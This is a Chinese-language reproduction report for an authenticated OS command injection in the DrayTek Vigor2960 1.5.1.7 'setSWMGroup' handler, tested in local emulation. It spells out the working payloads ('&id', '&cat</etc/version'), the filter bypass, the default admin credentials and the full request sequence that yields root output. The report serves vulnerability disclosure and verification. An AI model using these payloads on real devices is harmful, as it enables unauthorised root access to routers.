# VULN-swmgroup-cmdinj —— DrayTek Vigor2960 1.5.1.7 认证后 `action=setSWMGroup` 的 `group_member` 参数 OS 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=setSWMGroup` 处理（handler vaddr 0x210c4 / file offset 0x190c4）。读 `table`、`name`、`password_status`、`password`、`group_member` 五个 `cgiGetValue`，只过共享弱过滤 0xad38（把 `; % \` | > 空格 ' " $ TAB LF CR` 换成 `+`、把 `&&` 换成 `++`，**单个 `&` 保留**），然后拼
  `/etc/init.d/swm group %s %s %s %s %s`（格式串 0x376c8）交给 `system()`（0x211cc）
- 触发机理：`group_member` 是最后一个 `%s`，不加引号、无 MAC 校验；单个 `&` 把 shell 命令行切开：
  `/etc/init.d/swm group 1 w4v 0 w4vpass 00:11:22:33:44:55 & id`。注入命令的 stdout 由 CGI 继承，出现在 HTTP 响应正文最前面（JSON 状态行之前）
- 可观察现象（对照 → 触发）：
  - 对照：`group_member=00:11:22:33:44:55`（admin 会话）→ HTTP 200，正文只有 JSON 状态（`{"response": {"status": 0, …}}`）
  - 触发：`group_member=00:11:22:33:44:55&id` → HTTP 200，正文以 `uid=0(root) gid=0(root)` 开头
  - 触发 2：`group_member=00:11:22:33:44:55&cat</etc/version` → 正文以版本横幅 `Vigor2960\n1.5.1.7_Beta\n1.0\n2026-09-01 20:42:20\n8229` 开头
  - 上下文：`group_member=00:11:22:33:44:55;id` → 分号被 0xad38 中和，正文只有 JSON
  - 上下文 2：触发 body 不带会话 Cookie → HTTP 200 `status -10`
- 证据（本目录）：
  - `evidence/VULN-swmgroup-cmdinj.pcap` —— 129 帧真实 dumpcap 抓包（sha256 `8aacacff183fc578c3c535a6746ddb9dbb924dac5bbe75d60223abf737e5d597`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-swmgroup-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（权限门 `bl 0x1e0d4; cmp r0,#6; ble`，要求 level > 6；固件出厂默认口令 `admin/admin`，仅本地仿真环境使用）；无会话返回 `status -10`
- 过滤函数 0xad38 只保留单个 `&`：`;`、`|`、空格、引号、`$` 等都被换成 `+`，所以 payload 必须用 `&`（PoC 用 `;id` 做对照）
- 命令输出直接回显在 HTTP 响应正文里，**判据是响应正文里的 `id` 输出与 `/etc/version` 内容**（不是 HTTP 200 本身）
- 该 handler 自己会 `uci set swm_group.<table>.*` + `uci commit swm_group`，所以每次请求都会写 `swm_group` 的 group 1；PoC 在最后发一条干净的 `setSWMGroup`（纯 MAC）请求把 group 1 还原（hunt 阶段也用同样方式还原）
- 注入只做了只读命令（`id`、`cat /etc/version`）；未改其他配置、未持久化
- 本 handler 不崩溃（无 SIGSEGV），本次未涉及
- 明确规定不覆盖：真机；其他 SWM action（`setSWMOption` / `setSWMProfile`，后者单独见 `REPORT-VULN-swmprofile-cmdinj.md`）；`group_member` 的其他注入形式

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑 vendor lighttpd（mod_cgi 调 `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`；本次验证实例容器名 `vigor2960-rv2`、宿主端口 18122，验证完 `docker rm -f`
- 容器内只有 lighttpd 与 rootfs 脚本（`/etc/init.d/swm`），本漏洞不依赖其他 daemon
- 与真实设备的差异：qemu-user 仿真

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-swmgroup-cmdinj.py" \
     --target http://127.0.0.1:18096 --cve VULN-swmgroup-cmdinj \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次实际用的是 `--target http://127.0.0.1:18122`、`--capture-port 18122`（抓包 filter `tcp port 18122`，见 `evidence/MAP.tsv`）；换端口时把 `--target` 与 `--capture-port` 同步改掉即可（本 PoC 不需要 `docker exec`）。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-swmgroup-cmdinj.py --target http://127.0.0.1:18096`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-swmgroup-cmdinj.pcap`，129 帧，19588 字节，sha256 `8aacacff183fc578c3c535a6746ddb9dbb924dac5bbe75d60223abf737e5d597`
- 本次运行 nonce：`RV-9b69dc582ea86b424b714b54`（见 `MANIFEST.json`；`grep -ac` 该串在 PCAP 原始字节中出现 8 次，与 8 个请求的 `X-Repro-Nonce` 头一一对应，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18122`，started_at=`2026-12-22T03:59:25Z`，stopped_at=`2026-12-22T03:59:34Z`，tag=`rv-VULN-swmgroup-cmdinj-1797911965-2429692`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-9b69dc582ea86b424b714b54`
- `MANIFEST.json` verified_at：`2026-12-22T03:59:34Z`
- 复核：`capinfos evidence/VULN-swmgroup-cmdinj.pcap`；`grep -a 'RV-9b69dc582ea86b424b714b54' evidence/VULN-swmgroup-cmdinj.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，8 个 POST，8 个响应全为 200）：

| 请求帧 | 请求（`POST /cgi-bin/mainfunction.cgi`，解码后 body） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=…`（46 B） | 12 | 200，text/plain |
| 22 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=…`（105 B） | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR=…;path=/` |
| 36 | `action=setSWMGroup&table=1&name=w4v&password_status=0&password=w4vpass&group_member=00%3A11%3A22%3A33%3A44%3A55&rtick=…`（131 B，带会话，**对照**） | 42 | 200，仅 JSON |
| 52 | 同上但 `group_member=…%3Bid`（136 B，带会话，**`;` 上下文**） | 58 | 200，仅 JSON |
| 68 | 同 52 的触发 body（136 B，**无**会话 Cookie，**未认证上下文**） | 74 | 200，`status -10` |
| 84 | `group_member=…%26id`（136 B，带会话，**触发**） | 92 | 200，正文以 `uid=0(root) gid=0(root)` 开头 + JSON |
| 102 | `group_member=…%26cat%3C/etc/version`（156 B，带会话，**触发 2**） | 110 | 200，正文以版本横幅开头 + JSON |
| 120 | `group_member=00%3A11%3A22%3A33%3A44%3A55`（131 B，带会话，**还原**） | 124 | 200，仅 JSON |

### 5.2 关键响应 / 日志

- 对照（纯 MAC）：HTTP 200，正文 `{"response": {"status": 0,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}` —— 无命令输出
- `;id` 上下文：HTTP 200，正文只有同样的 JSON —— 分号被 0xad38 换成 `+`，注入不成立
- 未认证上下文：HTTP 200，正文 `{"response": {"status": -10,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`
- 触发（`&id`）：HTTP 200，正文

```
uid=0(root) gid=0(root)
{"response": {"status": 0,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}
```

  —— `uid=0(root) gid=0(root)` 是 `id` 的输出，handler 自身不会产生
- 触发 2（`&cat</etc/version`）：HTTP 200，正文

```
Vigor2960
1.5.1.7_Beta
1.0
2026-09-01 20:42:20
8229
{"response": {"status": 0,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}
```

- 差异只在 `group_member`：只有带 `&` 的两个触发请求在正文里出现了命令输出；纯 MAC 与 `;id` 没有
- 还原请求后 group 1 的 `swm_group` 条目回到纯 MAC 值（handler 自身的 `uci set` 行为已复原）

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200，body `admin`，带 cookie |
| 对照 | `group_member=00:11:22:33:44:55` | 200，只有 JSON，无命令输出 | 200，仅 JSON |
| 上下文 | `group_member=…;id` | 分号被过滤，无命令输出 | 200，仅 JSON |
| 上下文 | 触发 body 无会话 Cookie | `status -10` | 200，`status -10` |
| 触发 | `group_member=…&id` | 正文出现 `id` 输出 | 200，`uid=0(root) gid=0(root)` + JSON |
| 触发 2 | `group_member=…&cat</etc/version` | 正文出现版本横幅 | 200，`Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20 / 8229` |
| 还原 | 纯 MAC 请求 | 200，仅 JSON | 200，仅 JSON |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证其他固件版本
- 注入只做了只读命令（`id`、`cat /etc/version`）；未做写文件、改配置、持久化等后续利用
- 两条非注入对比（对照纯 MAC、`;id` 上下文）与两条上下文（无会话、`;` payload）都只验证了「不出现命令输出」，未穷举其他分隔符（`&&` 会被改写为 `++`、`|` 与空格会被换成 `+`，本次未逐一动态验证）
- handler 自身的 `uci set swm_group.<table>.*` 是它的正常行为；本 PoC 结尾已用干净请求还原 group 1。未检查容器内 `swm_group` 配置文件的逐字节 diff
- `evidence/VULN-swmgroup-cmdinj.pcap` 里可见对照请求的默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真，非真实设备凭据；Cookie 值不在本报告中出现）
- hunt 阶段证据（sealed JSON、无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt4/hunt/findings/VULN-swmgroup-cmdinj.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` handler `setSWMGroup` vaddr 0x210c4；命令格式串 `/etc/init.d/swm group %s %s %s %s %s` 0x376c8；`system` 调用 0x211cc 与回显到 `/dev/console` 的 0x211e8（`system@plt` 0xa470）；过滤函数 0xad38；会话门 0x1e0d4；rootfs 内 `/etc/init.d/swm` 的 `group()` 函数
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- 同一固件同类的其他命令注入复现：`REPORT-VULN-swmprofile-cmdinj.md`、`REPORT-VULN-ldap-search-dn-cmdinj.md`、`REPORT-VULN-settabledetail-pptpif-cmdinj.md`
